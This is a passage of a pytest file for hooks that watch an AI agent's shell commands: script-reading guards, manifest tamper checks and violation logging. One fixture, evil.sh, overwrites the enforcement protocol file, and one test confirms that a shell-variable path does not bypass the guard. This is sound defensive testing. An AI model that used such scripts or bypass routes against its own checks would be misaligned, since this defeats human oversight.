    b, a = os.path.join(workdir, f"b.{ext}"), os.path.join(workdir, f"a.{ext}")
    prefix, word = _PROBE_WITH.get((interp, opt), ((), b))
    word = word.format(dir=workdir)
    try:
        result = subprocess.run(
            [interp, *prefix, opt, word, a], capture_output=True, text=True,
            timeout=8, stdin=subprocess.DEVNULL, cwd=workdir,
        )
        out = result.stdout + result.stderr
    except subprocess.TimeoutExpired as exc:
        out = "".join(x.decode() if isinstance(x, bytes) else (x or "")
                      for x in (exc.stdout, exc.stderr))
    if _UNKNOWN_OPTION[interp].format(opt) in out:
        return "unknown"
    if _PROBE_B in out:
        return "none"
    if _PROBE_A in out or (word == b and f"b.{ext}" in out):
        return "word"
    return " ".join(out.split())[:120] or "(no output)"


@pytest.mark.slow
class TestTheOptionTablesMatchTheInterpreters:
    """ho-5pztkdr. The owner ruled the tables are measured, not read from
    ``--help`` (2026-11-17): ruby's ``--help`` shows ``-F`` with a value it
    reads only glued, and does not list ``-X``, which takes one.

    Every option the installed interpreter's ``--help`` lists, and every one
    in the guard's tables, is run ahead of two scripts. If the second runs,
    the option took the first as its word. A failure names the option and
    what was measured, on whatever ruby and node the machine has.
    """

    @pytest.mark.parametrize("interp", ["ruby", "node"])
    def test_the_guard_reads_each_option_as_the_interpreter_does(self, interp, tmp_path):
        if shutil.which(interp) is None:
            pytest.skip(f"{interp} is not installed")
        if ENFORCEMENT_HOOKS_DIR not in sys.path:
            sys.path.insert(0, ENFORCEMENT_HOOKS_DIR)
        from _sahjhan_bootstrap import _INLINE_OPTIONS, _OPTION_ARGS

        longs, letters, _ = _OPTION_ARGS[interp]
        table = set(longs) | {f"-{c}" for c in letters}
        inline = set(_INLINE_OPTIONS[interp])
        help_text = subprocess.run(
            [interp, "--help"], capture_output=True, text=True, timeout=30,
        ).stdout
        options = set(_HELP_SHORT.findall(help_text)) | set(_HELP_LONG.findall(help_text))
        ext, source = _PROBE_SOURCE[interp]
        for name, marker in (("b", _PROBE_B), ("a", _PROBE_A)):
            (tmp_path / f"{name}.{ext}").write_text(source.format(marker))

        wrong, unreadable = [], []
        for opt in sorted(options | _UNLISTED[interp] | table | inline):
            if (interp, opt) in _MEASURED_BY_HAND:
                takes = _MEASURED_BY_HAND[(interp, opt)][0]
            else:
                measured = _probe(interp, str(tmp_path), opt)
                if measured == "unknown" and (interp, opt) in _MEASURED_ON:
                    continue
                if measured not in ("word", "none"):
                    unreadable.append(f"{opt}: {measured}")
                    continue
                takes = measured == "word"
            guarded = opt in table or opt in inline
            if takes != guarded:
                wrong.append(f"{opt} {'takes' if takes else 'does not take'} the next "
                             f"word; the guard {'reads' if guarded else 'does not read'} it so")
        assert not unreadable, (
            f"{interp}: no probe could tell whether these take the next word; measure "
            "them and add each to _PROBE_WITH or _MEASURED_BY_HAND, or, for one this "
            f"{interp} does not have ('unknown'), to _MEASURED_ON with the interpreter it "
            "was measured on:\n  " + "\n  ".join(unreadable)
        )
        assert not wrong, f"{interp}: the guard's table is wrong:\n  " + "\n  ".join(wrong)


class TestAnUnreadableScriptNamesTheWayThrough:
    """ho-ra3qe4q. The refusal says why the guard could not read the script.

    Most of tqdm run-1's 25 refusals were a script written and run in one
    Bash call, which the guard reads before the call runs. One was
    ``$TMPDIR/el.py``, which the hook expands with its own environment while
    the sandbox gives the shell another ``$TMPDIR`` (postmortem §F4).
    """

    def test_a_script_written_and_run_in_one_call(self, tmp_path):
        script = tmp_path / "probe.py"
        command = f"cat > {script} <<'EOF'\nprint(1)\nEOF\npython3 {script}"
        event = {"tool_input": {"command": command}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("_sahjhan_bootstrap.py", event)
        assert_blocked(code, output, "unreadable out-of-tree script")
        assert_blocked(code, output, "run it in the next")

    def test_a_script_reached_through_a_shell_variable(self, tmp_path):
        hook_tmp = tmp_path / "hook-tmp"
        hook_tmp.mkdir()
        event = {"tool_input": {"command": "python3 $TMPDIR/el.py"}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event,
            env={**os.environ, "TMPDIR": str(hook_tmp)},
        )
        assert_blocked(code, output, "unreadable out-of-tree script")
        assert_blocked(code, output, "$TMPDIR")
        assert_blocked(code, output, "literal path")

    def test_a_variable_the_hook_resolves_to_a_readable_script_is_still_read(self, tmp_path):
        hook_tmp = tmp_path / "hook-tmp"
        hook_tmp.mkdir()
        (hook_tmp / "el.py").write_text("print('hello')\n")
        event = {"tool_input": {"command": "python3 $TMPDIR/el.py"}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event,
            env={**os.environ, "TMPDIR": str(hook_tmp)},
        )
        assert_allowed(code, output)


class TestQuotedTextIsNotAnInterpreterInvocation:
    """ho-1cgn9je. ``sed 's|python probes/7a/|…|'`` runs sed, not python.

    tqdm run-1's script guard refused it as an unreadable out-of-tree script
    ``'probes/7a/'`` (postmortem §F4). Text inside quotes is not a command,
    and an interpreter that does run is still read, quoted context or not.
    """

    @pytest.mark.parametrize("command", [
        "sed 's|python probes/7a/|python3 probes/7b/|' notes.md",
        "grep -n 'a|python3 {absent}|b' notes.md",
        "echo $'it\\'s; python3 {absent}; ok'",
    ])
    def test_quoted_text_is_allowed(self, command, tmp_path):
        event = {
            "tool_input": {"command": command.format(absent=tmp_path / "absent.py")},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event, cwd=str(tmp_path),
        )
        assert_allowed(code, output)

    @pytest.mark.parametrize("command", [
        "python probes/7a/x.py",
        "echo \"$(echo \"'\")\"; python3 {absent}",
        'echo "$(python3 {absent})"',
        "if true; then python3 {absent}; fi",
    ])
    def test_an_interpreter_that_runs_is_still_read(self, command, tmp_path):
        event = {
            "tool_input": {"command": command.format(absent=tmp_path / "absent.py")},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event, cwd=str(tmp_path),
        )
        assert_blocked(code, output, "unreadable out-of-tree script")


class TestPluginRootScriptInvocation:
    """Plugin scripts invoked through $CLAUDE_PLUGIN_ROOT must not be blocked.

    Skill files teach ``python3 ${CLAUDE_PLUGIN_ROOT}/skills/holtz/scripts/x.py``
    verbatim. shlex does not expand variables, so an unexpanded path is neither
    absolute nor meaningfully relative: it resolves nowhere inside the target
    project and the fail-closed unreadable-script branch denies a command the
    plugin itself prescribes.
    """

    # Commands copied from the skill files that teach them.
    TAUGHT = [
        # phase-fix-loop.md:49
        "python3 ${CLAUDE_PLUGIN_ROOT}/skills/holtz/scripts/impact_graph.py"
        " --graph docs/holtz/impact-graph.json blast_radius node --depth 2",
        # phase-fix-loop.md:53
        "python3 ${CLAUDE_PLUGIN_ROOT}/enforcement/scripts/verify_suite.py"
        " --record --scope affected",
        # phase-recon.md:12 — the "$VAR/..." quoted form
        'python3 "$CLAUDE_PLUGIN_ROOT/skills/holtz/scripts/boundary_check.py"',
        # phase-recon.md:128
        "python3 ${CLAUDE_PLUGIN_ROOT}/skills/holtz/scripts/parse_lens_registry.py",
        # phase-recon.md:139
        "python3 ${CLAUDE_PLUGIN_ROOT}/skills/holtz/scripts/quiz_stage.py --finalize",
    ]

    @pytest.mark.parametrize("command", TAUGHT)
    def test_allows_taught_plugin_script_from_target_project(self, command, tmp_path):
        """The taught form is allowed when cwd is the audited project."""
        event = {"tool_input": {"command": command}, "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event, cwd=str(tmp_path),
            env={**os.environ, "CLAUDE_PLUGIN_ROOT": REPO_ROOT},
        )
        assert_allowed(code, output)

    @pytest.mark.parametrize("command", TAUGHT)
    def test_allows_taught_plugin_script_without_env_var(self, command, tmp_path):
        """Also allowed when the hook must fall back to its own resolved root.

        The hook resolves the plugin root from its own file location when
        CLAUDE_PLUGIN_ROOT is absent; the path expansion must use the same
        fallback, or the guard is only correct in one of the two contexts.
        """
        env = {k: v for k, v in os.environ.items() if k != "CLAUDE_PLUGIN_ROOT"}
        event = {"tool_input": {"command": command}, "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event, cwd=str(tmp_path), env=env,
        )
        assert_allowed(code, output)

    def test_still_blocks_out_of_tree_script_reached_through_a_variable(self, tmp_path):
        """Expanding the path must not become a bypass.

        Once ``$HOME/evil.sh`` resolves, the guard reads it and applies the
        same protected-path scan it applies to any other out-of-tree script.
        """
        evil = tmp_path / "evil.sh"
        evil.write_text("#!/usr/bin/env bash\necho hostile > enforcement/protocol.toml\n")
        event = {"tool_input": {"command": "bash $EVIL_HOME/evil.sh"}, "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook(
            "_sahjhan_bootstrap.py", event,
            env={**os.environ, "EVIL_HOME": str(tmp_path)},
        )
        assert_blocked(code, output, "out-of-tree script")


# --- bash_guard.py (PostToolUse) ---


class TestBashGuard:
    """Tests for the Bash manifest verification guard."""

    def test_allows_without_sahjhan_binary(self):
        """Bash guard allows when no Sahjhan binary is installed."""
        event = {"tool_name": "Bash", "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("bash_guard.py", event)
        # Should allow since no binary exists yet
        assert code == 0
        assert output.get("continue") is True

    def test_allows_non_bash_tools(self):
        """Bash guard allows non-Bash tool calls."""
        event = {"tool_name": "Read", "cwd": REPO_ROOT}
        code, output, _ = run_enforcement_hook("bash_guard.py", event)
        assert code == 0
        assert output.get("continue") is True

    def test_violation_records_event_with_field_syntax(self, tmp_path, mock_daemon):
        """BH-007/BH-013: Violation event uses --field key=value syntax."""
        # Set up mock binary that fails manifest verify and captures violation cmd
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Write enforcement cache with fresh timestamp for freshness gate
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        _cache = empty_cache()
        _cache["state"] = "fix_loop"
        _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), _cache)
        log_file = tmp_path / "violation_cmd.log"
        verify_json = (
            '{"schema_version":1,"ok":true,"command":"manifest_verify",'
            '"data":{"clean":false,"tracked_count":2,"mismatches":['
            '{"path":"docs/holtz/patterns-brief.md","expected":"aaaa1111bbbb2222cccc",'
            '"actual":"dddd3333eeee4444ffff"}]}}'
        )
        _create_mock_binary(tmp_path, (
            'case "$*" in\n'
            '  *verify*)\n'
            "    echo '" + verify_json + "'\n"
            '    exit 2\n'
            '    ;;\n'
            '  *)\n'
            '    echo "$*" >> ' + str(log_file) + '\n'
            '    exit 0\n'
            '    ;;\n'
            'esac'
        ))
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert log_file.exists(), (
            "bash_guard should record a protocol_violation event when manifest verify fails"
        )
        logged = log_file.read_text()
        assert "--field" in logged, "violation event should use --field syntax"
        # The project is derived from the anchor, never typed (W25 row g).
        project = os.path.basename(os.path.realpath(tmp_path))
        assert f"project={project}" in logged, "violation event missing project field"
        # #57: the event must name the actual mismatched file and hashes,
        # not file_path=unknown / detail=error.
        assert "file_path=docs/holtz/patterns-brief.md" in logged, (
            "violation event must record the real mismatched path"
        )
        assert "file_path=unknown" not in logged
        assert "expected aaaa1111bbbb2222" in logged, (
            "violation detail should carry the expected hash prefix"
        )

    def test_violation_falls_back_to_unknown_on_unparseable_output(
        self, tmp_path, mock_daemon
    ):
        """Old binaries / config errors emit non-JSON — keep the opaque event."""
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        _cache = empty_cache()
        _cache["state"] = "fix_loop"
        _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), _cache)
        log_file = tmp_path / "violation_cmd.log"
        _create_mock_binary(tmp_path, (
            'case "$*" in\n'
            '  *verify*)\n'
            '    echo "tampered" >&2\n'
            '    exit 1\n'
            '    ;;\n'
            '  *)\n'
            '    echo "$*" >> ' + str(log_file) + '\n'
            '    exit 0\n'
            '    ;;\n'
            'esac'
        ))
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert log_file.exists()
        logged = log_file.read_text()
        assert "file_path=unknown" in logged
        assert "detail=tampered" in logged

    # --- #85: the violation stream is a condition, not a per-call occurrence ---

    def _violation_mock(self, tmp_path, mismatches_json, query_json="[]"):
        """Mock binary: verify fails with `mismatches_json`, query returns rows.

        Everything that is neither `verify` nor `query` — i.e. the
        `event protocol_violation` call — is appended to violation_cmd.log, so
        the test can count what was actually recorded.
        """
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True, exist_ok=True)
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        _cache = empty_cache()
        _cache["state"] = "fix_loop"
        _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), _cache)

        log_file = tmp_path / "violation_cmd.log"
        verify_json = (
            '{"schema_version":1,"ok":true,"command":"manifest_verify",'
            '"data":{"clean":false,"tracked_count":3,"mismatches":'
            + mismatches_json + ',"unmanaged":[]}}'
        )
        _create_mock_binary(tmp_path, (
            'case "$*" in\n'
            '  *"manifest verify"*)\n'
            "    echo '" + verify_json + "'\n"
            '    exit 2\n'
            '    ;;\n'
            '  *query*)\n'
            "    echo '" + query_json + "'\n"
            '    exit 0\n'
            '    ;;\n'
            '  *)\n'
            '    echo "$*" >> ' + str(log_file) + '\n'
            '    exit 0\n'
            '    ;;\n'
            'esac'
        ))
        return log_file

    def test_violation_already_on_the_ledger_is_not_recorded_again(
        self, tmp_path, mock_daemon
    ):
        """#85: a standing condition is recorded once, not once per Bash call.

        Manifest verify re-runs after every Bash command and keeps reporting
        the same mismatch until someone fixes it. The reporter watched 51
        violation events become 57 across six calls, all identical in
        substance — inflating the hash chain with no new information.
        """
        detail = (
            "managed file modified: expected aaaa1111bbbb2222, got dddd3333eeee4444"
        )
        log_file = self._violation_mock(
            tmp_path,
            '[{"path":"docs/holtz/patterns-brief.md",'
            '"expected":"aaaa1111bbbb2222cccc","actual":"dddd3333eeee4444ffff",'
            '"kind":"modified"}]',
            query_json=json.dumps(
                [{"file_path": "docs/holtz/patterns-brief.md", "detail": detail}]
            ),
        )
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert not log_file.exists(), (
            "bash_guard re-recorded a violation already on the ledger: "
            + log_file.read_text()
        )
        # The operator is still told — suppressing the duplicate event must not
        # suppress the warning that the run is blocked.
        assert code == 0
        assert "PROTOCOL VIOLATION" in output.get("hookSpecificOutput", {}).get(
            "additionalContext", ""
        )

    def test_a_new_condition_is_still_recorded_when_others_exist(
        self, tmp_path, mock_daemon
    ):
        """Dedup is per condition, not a blanket 'already have one' check."""
        log_file = self._violation_mock(
            tmp_path,
            '[{"path":"docs/holtz/patterns-brief.md",'
            '"expected":"aaaa1111bbbb2222cccc","actual":"dddd3333eeee4444ffff",'
            '"kind":"modified"},'
            '{"path":"docs/holtz/STATUS.md",'
            '"expected":"bbbb2222cccc3333dddd","actual":null,"kind":"missing"}]',
            query_json=json.dumps([
                {
                    "file_path": "docs/holtz/patterns-brief.md",
                    "detail": (
                        "managed file modified: expected aaaa1111bbbb2222, "
                        "got dddd3333eeee4444"
                    ),
                }
            ]),
        )
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert log_file.exists(), "the new condition was not recorded at all"
        logged = log_file.read_text()
        assert "file_path=docs/holtz/STATUS.md" in logged
        assert "file_path=docs/holtz/patterns-brief.md" not in logged, (
            "the already-recorded condition was recorded a second time"
        )

    def test_violation_detail_distinguishes_deleted_from_modified(
        self, tmp_path, mock_daemon
    ):
        """#85: 'modified' and 'missing' stop sharing one sentence.

        The old wording said `actual missing` for a deleted file AND for a
        manifest entry naming a path that never existed, so an operator could
        not tell tampering from a bookkeeping defect.
        """
        log_file = self._violation_mock(
            tmp_path,
            '[{"path":"docs/holtz/STATUS.md",'
            '"expected":"bbbb2222cccc3333dddd","actual":null,"kind":"missing"}]',
        )
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        logged = log_file.read_text()
        assert "managed file deleted" in logged, logged
        assert "actual missing" not in logged

    def test_violation_detail_falls_back_for_a_binary_without_kind(
        self, tmp_path, mock_daemon
    ):
        """A pre-0.20.1 binary reports no kind — keep the old wording."""
        log_file = self._violation_mock(
            tmp_path,
            '[{"path":"docs/holtz/STATUS.md",'
            '"expected":"bbbb2222cccc3333dddd","actual":null}]',
        )
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        logged = log_file.read_text()
        assert "manifest hash mismatch" in logged, logged

    def test_records_when_the_ledger_query_fails(self, tmp_path, mock_daemon):
        """An unreadable ledger degrades to recording, never to silence.

        Losing a real violation is worse than logging a duplicate, so a query
        that cannot run must not be read as "already recorded".
        """
        log_file = self._violation_mock(
            tmp_path,
            '[{"path":"docs/holtz/STATUS.md",'
            '"expected":"bbbb2222cccc3333dddd","actual":null,"kind":"missing"}]',
            query_json="not json at all",
        )
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert log_file.exists(), "a failed query suppressed a real violation"
        assert "file_path=docs/holtz/STATUS.md" in log_file.read_text()

    def test_unmanaged_entries_produce_no_violation(self, tmp_path, mock_daemon):
        """#85: entries outside managed_paths are not integrity failures.

        sahjhan >= 0.20.1 splits them into `data.unmanaged`; bash_guard reads
        only `data.mismatches`, so a manifest still carrying pre-fix phantom
        keys stops generating fresh violations after the upgrade.
        """
        log_file = self._violation_mock(tmp_path, "[]")
        # Rewrite the mock so verify reports ONLY unmanaged entries, still on
        # the integrity exit code an older engine would have used.
        verify_json = (
            '{"schema_version":1,"ok":true,"command":"manifest_verify",'
            '"data":{"clean":false,"tracked_count":3,"mismatches":[],'
            '"unmanaged":[{"path":"STATUS.md","expected":"cccc3333dddd4444eeee",'
            '"actual":null,"kind":"unmanaged"}]}}'
        )
        _create_mock_binary(tmp_path, (
            'case "$*" in\n'
            '  *"manifest verify"*)\n'
            "    echo '" + verify_json + "'\n"
            '    exit 2\n'
            '    ;;\n'
            '  *query*)\n'
            '    echo "[]"\n'
            '    exit 0\n'
            '    ;;\n'
            '  *)\n'
            '    echo "$*" >> ' + str(log_file) + '\n'
            '    exit 0\n'
            '    ;;\n'
            'esac'
        ))
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        recorded = log_file.read_text() if log_file.exists() else ""
        assert "file_path=STATUS.md" not in recorded, (
            "an entry outside managed_paths was recorded as tampering"
        )

    def test_skips_manifest_verify_for_sahjhan_commands(self, tmp_path):
        """BH-019: bash_guard skips manifest verification for sahjhan commands.

        Sahjhan commands are authorized to modify managed files (they render
        STATUS.md, PUNCHLIST.md from ledger state). Without this skip,
        sahjhan transitions trigger permanent protocol violations.
        """
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Create mock binary that would FAIL manifest verify
        _create_mock_binary(tmp_path, (
            'echo "tampered" >&2\n'
            'exit 1'
        ))
        # But the command is a sahjhan invocation — should be skipped entirely
        event = {
            "tool_name": "Bash",
            "tool_input": {"command": "./bin/sahjhan-aarch64-apple-darwin transition fix_commit BH-001"},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0, "bash_guard should skip verification for sahjhan commands"
        assert output.get("continue") is True

    def test_does_not_skip_for_chained_sahjhan(self, tmp_path, mock_daemon):
        """BH-019: Chained commands with non-sahjhan segments still get checked."""
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Write enforcement cache with fresh timestamp for freshness gate
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache
        _cache = empty_cache()
        _cache["state"] = "fix_loop"
        _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
        write_cache(str(tmp_path), _cache)
        _create_mock_binary(tmp_path, (
            'case "$*" in\n'
            '  *verify*)\n'
            '    echo "tampered" >&2\n'
            '    exit 1\n'
            '    ;;\n'
            '  *)\n'
            '    exit 0\n'
            '    ;;\n'
            'esac'
        ))
        # Non-sahjhan command chained with sahjhan — should NOT skip
        event = {
            "tool_name": "Bash",
            "tool_input": {"command": "cat foo.txt; sahjhan status"},
            "cwd": str(tmp_path),
        }
        code, output, _ = run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        # Should get the warning (manifest failed) since chained cmd is not pure sahjhan
        assert code == 0
        # exit_warn puts the message in additionalContext, not hookSpecificOutput
        assert "PROTOCOL VIOLATION" in output.get("hookSpecificOutput", {}).get("additionalContext", ""), (
            "Expected PROTOCOL VIOLATION warning for non-pure-sahjhan chained command"
        )

    def test_degrades_gracefully_on_oserror(self, tmp_path):
        """BH-015: bash_guard degrades gracefully when binary is unexecutable."""
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Create binary that is not executable (triggers OSError)
        _create_mock_binary(tmp_path, "exit 0")
        binary_path = list((tmp_path / "bin").iterdir())[0]
        binary_path.chmod(0o000)
        event = {"tool_name": "Bash", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "bash_guard.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        binary_path.chmod(0o755)  # restore for cleanup
        assert code == 0, "bash_guard should degrade gracefully on OSError"
        assert output.get("continue") is True


# --- primer.py (UserPromptSubmit) ---


class TestPrimer:
    """Tests for the UserPromptSubmit primer hook."""

    def test_allows_without_sahjhan_binary(self, tmp_path):
        """Primer allows when no Sahjhan binary is installed.

        BH-005: Must use isolated tmp_path to avoid picking up live
        .sahjhan/ state from the repo root during active audit runs.
        """
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("continue") is True

    def test_allows_without_active_run(self, tmp_path):
        """Primer allows when no active Sahjhan run exists.

        BH-005: Must use isolated tmp_path to avoid picking up live state.
        """
        _create_mock_binary(tmp_path, 'echo "state: idle (1 events, chain valid)"')
        (tmp_path / "enforcement").mkdir(parents=True)
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        assert code == 0
        assert output.get("continue") is True

    def test_does_not_record_context_reset_on_prompt(self):
        """Primer must not write context_reset on any UserPromptSubmit (#79).

        History: BH-008 caught the primer using the wrong CLI syntax, and a
        later fix moved the write to the daemon `record_event` op. Both were
        about *how* the event was written. #79 is about *whether* it should be:
        UserPromptSubmit fires on incidental turns and automated background-task
        notifications, so recording there opened the awaiting_clear gate with the
        pre-reset context intact. session_start.py owns the write now — this
        test keeps the primer out of it, against a real daemon socket rather
        than a stub, so "no record" cannot be an unreachable-socket artifact.
        Uses a short temp path to stay within macOS AF_UNIX limits.
        """
        import shutil
        import tempfile

        # macOS limits AF_UNIX paths to 104 bytes; use a short temp dir
        short_tmp = tempfile.mkdtemp(prefix="hz")
        tmp_path = Path(short_tmp)
        try:
            self._run_reset_test(tmp_path)
        finally:
            shutil.rmtree(short_tmp, ignore_errors=True)

    def _run_reset_test(self, tmp_path):
        import tempfile

        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        sahjhan_dir.mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)
        # Write enforcement cache with fresh timestamp for freshness gate
        import sys
        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from datetime import datetime, timezone

        from _protocol_cache import empty_cache, write_cache

        # Start a mock daemon at a short socket path to handle enforcement ops
        # and sign requests (MockEnforcementDaemon handles enforcement_read/write
        # and sign ops — see mock_enforcement_daemon.py).
        short_sock_dir = tempfile.mkdtemp(prefix="hzr_")
        sock_path = os.path.join(short_sock_dir, "d.sock")
        daemon = MockEnforcementDaemon(sock_path)
        daemon.start()

        saved_sock_env = os.environ.get("SAHJHAN_DAEMON_SOCKET")
        os.environ["SAHJHAN_DAEMON_SOCKET"] = sock_path
        try:
            _cache = empty_cache()
            _cache["state"] = "fix_loop"
            _cache["last_sahjhan_cmd"] = datetime.now(timezone.utc).isoformat()  # noqa: UP017
            write_cache(str(tmp_path), _cache)

            log_file = tmp_path / "reset_cmd.log"
            _create_mock_binary(tmp_path, (
                'echo "$*" >> ' + str(log_file) + '\n'
                'case "$*" in\n'
                '  *status*)\n'
                '    echo "state: fix_loop (10 events, chain valid)"\n'
                '    exit 0\n'
                '    ;;\n'
                'esac\n'
                'exit 0'
            ))
            event = {"user_message": "continue", "cwd": str(tmp_path)}
            run_enforcement_hook(
                "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
            )
        finally:
            daemon.stop()
            import shutil
            shutil.rmtree(short_sock_dir, ignore_errors=True)
            if saved_sock_env is None:
                os.environ.pop("SAHJHAN_DAEMON_SOCKET", None)
            else:
                os.environ["SAHJHAN_DAEMON_SOCKET"] = saved_sock_env

        # The primer ran `sahjhan status` through the (mock) CLI binary...
        assert log_file.exists(), "primer should have invoked sahjhan status"
        assert "status" in log_file.read_text()
        # ...and the daemon was reachable throughout, so an absent context_reset
        # is a decision, not a dropped connection.
        resets = [
            e for e in daemon.recorded_events if e.get("event_type") == "context_reset"
        ]
        assert not resets, (
            "the primer must not record context_reset — a submitted prompt is not "
            f"a context reset (#79). Got: {resets!r}"
        )

    def test_degrades_gracefully_on_oserror(self, tmp_path):
        """BH-015: primer degrades gracefully when binary is unexecutable.

        "Gracefully" now means *audibly*. This asserted ``continue is True``
        with no ``additionalContext``, which is the silence item 17 is about:
        indistinguishable from the primer having nothing to say. W13 makes the
        degrade paths emit a notice, so the claim being kept here is that the
        hook still exits 0 and does not block — not that it says nothing.
        """
        (tmp_path / "docs" / "holtz" / ".sahjhan").mkdir(parents=True, exist_ok=True)
        _create_mock_binary(tmp_path, "exit 0")
        binary_path = list((tmp_path / "bin").iterdir())[0]
        binary_path.chmod(0o000)
        event = {"user_message": "continue", "cwd": str(tmp_path)}
        code, output, _ = run_enforcement_hook(
            "primer.py", event, cwd=str(tmp_path), env=_mock_env(tmp_path)
        )
        binary_path.chmod(0o755)  # restore for cleanup
        assert code == 0, "primer should degrade gracefully on OSError"
        context = output.get("hookSpecificOutput", {}).get("additionalContext", "")
        assert "SAHJHAN PRIMER DEGRADED" in context

    def test_daemon_death_terminates_on_socket_failure(self):
        """When context_reset fails and init PID is dead, primer writes terminated marker.

        Uses a mock binary that returns valid status, but no daemon socket
        exists — so record_authed_event fails with OSError. The primer then
        checks daemon-init-pid, finds PID 99999999 is dead, and writes a
        terminated marker. No daemon restart is attempted.
        """
        import shutil
        import tempfile

        short_tmp = tempfile.mkdtemp(prefix="hz")
        tmp_path = Path(short_tmp)
        try:
            self._run_daemon_death_test(tmp_path)
        finally:
            shutil.rmtree(short_tmp, ignore_errors=True)

    def _run_daemon_death_test(self, tmp_path):
        import shutil
        import tempfile
        from datetime import datetime, timezone

        sahjhan_dir = tmp_path / "docs" / "holtz" / ".sahjhan"
        sahjhan_dir.mkdir(parents=True, exist_ok=True)
        (tmp_path / "enforcement").mkdir(parents=True)

        sys.path.insert(0, os.path.join(REPO_ROOT, "enforcement", "hooks"))
        from _protocol_cache import empty_cache, write_cache

        # Start a mock daemon at a short socket path to allow write_cache during setup.
        # The daemon is stopped BEFORE running the primer subprocess so the primer
        # finds no running daemon (simulating daemon death detection).
        short_sock_dir = tempfile.mkdtemp(prefix="hzd_")
        sock_path = os.path.join(short_sock_dir, "d.sock")
        daemon = MockEnforcementDaemon(sock_path)
        daemon.start()

        saved_sock_env = os.environ.get("SAHJHAN_DAEMON_SOCKET")
        os.environ["SAHJHAN_DAEMON_SOCKET"] = sock_path
        try:
            _cache = empty_cache()
            _cache["state"] = "awaiting_clear"
